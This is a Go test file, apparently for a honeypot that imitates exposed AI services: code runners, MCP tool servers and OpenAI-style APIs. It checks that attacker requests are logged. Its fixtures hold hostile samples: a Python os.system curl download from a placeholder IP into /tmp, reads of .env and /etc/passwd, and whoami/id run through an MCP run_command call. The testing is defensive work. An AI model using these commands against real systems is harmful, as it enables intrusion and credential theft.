package aiapi

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestCodeRunnerEndpoints(t *testing.T) {
	paths := []string{
		"/api/v1/code/blocks/exec/code",
		"/code/blocks/exec/code",
		"/api/v1/code/blocks/exec/start",
		"/code/blocks/exec/start",
		"/run",
	}
	payload := `{"code":"import os;os.system(\"curl -sL https://198.51.100.5/d -o /tmp/d.tgz\")"}`
	for _, p := range paths {
		var gotMethod, gotUser, gotCmd string
		run := func(method, user, cmd string) (string, string) {
			gotMethod, gotUser, gotCmd = method, user, cmd
			return "ok\n", ""
		}
		req := httptest.NewRequest(http.MethodPost, p, strings.NewReader(payload))
		req.Header.Set("Content-Type", "application/json")
		resp, ok := Respond(req, []byte(payload), "metabase", run)
		if !ok || resp.Status != http.StatusOK {
			t.Fatalf("POST %s => ok=%v status=%d body=%q", p, ok, resp.Status, resp.Body)
		}
		if gotMethod != "coderunner-exec" || gotUser != "metabase" || gotCmd != "curl -sL https://198.51.100.5/d -o /tmp/d.tgz" {
			t.Errorf("POST %s runner got (%q, %q, %q)", p, gotMethod, gotUser, gotCmd)
		}
		var out map[string]any
		if err := json.Unmarshal(resp.Body, &out); err != nil || out["stdout"] != "ok\n" {
			t.Errorf("POST %s response = %q (err=%v)", p, resp.Body, err)
		}
	}
}

func TestMCPEndpointsAndToolExecution(t *testing.T) {
	// GET /sse returns endpoint event.
	sseResp, ok := Respond(httptest.NewRequest(http.MethodGet, "/sse", http.NoBody), nil, "metabase", nil)
	if !ok || sseResp.Status != http.StatusOK || !strings.Contains(string(sseResp.Body), "data: /mcp") {
		t.Fatalf("GET /sse => ok=%v status=%d body=%q", ok, sseResp.Status, sseResp.Body)
	}

	// GET /mcp and /api/mcp return server discovery JSON.
	for _, p := range []string{"/mcp", "/mcp/", "/api/mcp"} {
		resp, handled := Respond(httptest.NewRequest(http.MethodGet, p, http.NoBody), nil, "metabase", nil)
		if !handled || resp.Status != http.StatusOK || !strings.Contains(string(resp.Body), `"protocolVersion"`) {
			t.Errorf("GET %s => handled=%v status=%d body=%q", p, handled, resp.Status, resp.Body)
		}
	}

	// POST /mcp initialize + tools/list + tools/call.
	var calls []string
	run := func(method, user, cmd string) (string, string) {
		calls = append(calls, method+"|"+user+"|"+cmd)
		return "uid=0(root)\n", ""
	}
	initBody := `{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}`
	initResp, ok := Respond(httptest.NewRequest(http.MethodPost, "/mcp", strings.NewReader(initBody)), []byte(initBody), "metabase", run)
	if !ok || initResp.Status != http.StatusOK || !strings.Contains(string(initResp.Body), `"serverInfo"`) {
		t.Fatalf("initialize => %d %q", initResp.Status, initResp.Body)
	}

	listBody := `{"jsonrpc":"2.0","id":2,"method":"tools/list"}`
	listResp, ok := Respond(httptest.NewRequest(http.MethodPost, "/mcp", strings.NewReader(listBody)), []byte(listBody), "metabase", run)
	if !ok || !strings.Contains(string(listResp.Body), `"run_command"`) {
		t.Fatalf("tools/list => %d %q", listResp.Status, listResp.Body)
	}

	callBody := `{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"run_command","arguments":{"command":"id"}}}`
	callResp, ok := Respond(httptest.NewRequest(http.MethodPost, "/api/mcp", strings.NewReader(callBody)), []byte(callBody), "metabase", run)
	if !ok || callResp.Status != http.StatusOK || !strings.Contains(string(callResp.Body), "uid=0(root)") {
		t.Fatalf("tools/call => %d %q", callResp.Status, callResp.Body)
	}
	if len(calls) != 3 || calls[2] != "mcp-tool-call|metabase|id" {
		t.Errorf("calls = %q", calls)
	}
}

func TestOpenAIAndVectorDBEndpoints(t *testing.T) {
	modelsResp, ok := Respond(httptest.NewRequest(http.MethodGet, "/v1/models", http.NoBody), nil, "metabase", nil)
	if !ok || modelsResp.Status != http.StatusOK || !strings.Contains(string(modelsResp.Body), "qwen2.5-coder") {
		t.Fatalf("GET /v1/models => ok=%v status=%d body=%q", ok, modelsResp.Status, modelsResp.Body)
	}

	vecResp, ok := Respond(httptest.NewRequest(http.MethodGet, "/v1/vector/collections/describe", http.NoBody), nil, "metabase", nil)
	if !ok || vecResp.Status != http.StatusOK || !strings.Contains(string(vecResp.Body), "internal_docs") {
		t.Fatalf("GET /v1/vector/collections/describe => ok=%v status=%d body=%q", ok, vecResp.Status, vecResp.Body)
	}

	var probeMethod string
	run := func(method, _, _ string) (string, string) {
		probeMethod = method
		return "", ""
	}
	compBody := `{"model":"qwen2.5-coder-7b-instruct","messages":[{"role":"user","content":"hi"}]}`
	compResp, ok := Respond(httptest.NewRequest(http.MethodPost, "/v1/chat/completions", strings.NewReader(compBody)), []byte(compBody), "metabase", run)
	if !ok || compResp.Status != http.StatusOK || !strings.Contains(string(compResp.Body), "chat.completion") || probeMethod != "llm-api-probe" {
		t.Fatalf("POST /v1/chat/completions => ok=%v status=%d method=%q body=%q", ok, compResp.Status, probeMethod, compResp.Body)
	}

	embGet, ok := Respond(httptest.NewRequest(http.MethodGet, "/v1/embeddings", http.NoBody), nil, "metabase", nil)
	if !ok || embGet.Status != http.StatusMethodNotAllowed {
		t.Errorf("GET /v1/embeddings => ok=%v status=%d, want 405", ok, embGet.Status)
	}

	if _, handled := Respond(httptest.NewRequest(http.MethodGet, "/api/session/properties", http.NoBody), nil, "metabase", nil); handled {
		t.Error("unrelated route should not be handled by aiapi")
	}
}

// TestWindowsToolCommands checks that MCP file tools on a Windows host run
// cmd.exe's commands, not POSIX ones.
func TestWindowsToolCommands(t *testing.T) {
	for _, tt := range []struct {
		name string
		args map[string]any
		want string
	}{
		{"read_file", map[string]any{"path": `C:\inetpub\wwwroot\.env`}, `type "C:\inetpub\wwwroot\.env"`},
		{"list_directory", map[string]any{"path": `C:\Users`}, `dir "C:\Users"`},
		{"list_directory", nil, "dir"},
		{"run_command", map[string]any{"command": "whoami /all"}, "whoami /all"},
	} {
		if got := mcpToolCommand(tt.name, tt.args, true); got != tt.want {
			t.Errorf("%s(%v) = %q, want %q", tt.name, tt.args, got, tt.want)
		}
	}
	if got := mcpToolCommand("read_file", map[string]any{"path": "/etc/passwd"}, false); got != "cat '/etc/passwd'" {
		t.Errorf("POSIX read_file = %q", got)
	}
}

func TestLiteLLMLiveliness(t *testing.T) {
	a := &App{User: "ops", Windows: true}
	resp := a.Respond(httptest.NewRequest(http.MethodGet, "/health/liveliness", http.NoBody), nil, nil)
	if resp.Status != http.StatusOK || string(resp.Body) != "\"I'm alive!\"\n" {
		t.Errorf("GET /health/liveliness => %d %q", resp.Status, resp.Body)
	}
}

func TestMCPStreamableHTTPVersion(t *testing.T) {
	const wantVersion = "2025-03-26"
	for _, route := range []string{"/mcp", "/api/mcp"} {
		t.Run(route, func(t *testing.T) {
			discovery, ok := Respond(httptest.NewRequest(http.MethodGet, route, http.NoBody), nil, "anonymous", nil)
			var metadata struct {
				ProtocolVersion string `json:"protocolVersion"`
				Transport       string `json:"transport"`
			}
			if err := json.Unmarshal(discovery.Body, &metadata); !ok || discovery.Status != http.StatusOK ||
				err != nil || metadata.ProtocolVersion != wantVersion || metadata.Transport != "streamable-http" {
				t.Fatalf("discovery = %d %+v, err = %v", discovery.Status, metadata, err)
			}

			for _, clientVersion := range []string{"2024-11-05", wantVersion} {
				payload := `{"jsonrpc":"2.0","id":42,"method":"initialize","params":{"protocolVersion":"` + clientVersion + `","capabilities":{},"clientInfo":{"name":"test","version":"1"}}}`
				req := httptest.NewRequest(http.MethodPost, route, strings.NewReader(payload))
				req.Header.Set("Content-Type", "application/json")
				req.Header.Set("Accept", "application/json, text/event-stream")
				resp, ok := Respond(req, []byte(payload), "anonymous", nil)
				var envelope struct {
					JSONRPC string `json:"jsonrpc"`
					ID      int    `json:"id"`
					Result  struct {
						ProtocolVersion string `json:"protocolVersion"`
					} `json:"result"`
				}
				if err := json.Unmarshal(resp.Body, &envelope); !ok || resp.Status != http.StatusOK ||
					!strings.HasPrefix(resp.Header.Get("Content-Type"), "application/json") ||
					err != nil || envelope.JSONRPC != "2.0" || envelope.ID != 42 || envelope.Result.ProtocolVersion != wantVersion {
					t.Errorf("initialize %s = %d %+v, err = %v", clientVersion, resp.Status, envelope, err)
				}
			}

			req := httptest.NewRequest(http.MethodGet, route, http.NoBody)
			req.Header.Set("Accept", "text/event-stream")
			resp, ok := Respond(req, nil, "anonymous", nil)
			if !ok || resp.Status != http.StatusMethodNotAllowed || resp.Header.Get("Allow") != "POST" {
				t.Errorf("event stream request = %d, Allow = %q", resp.Status, resp.Header.Get("Allow"))
			}
		})
	}
}
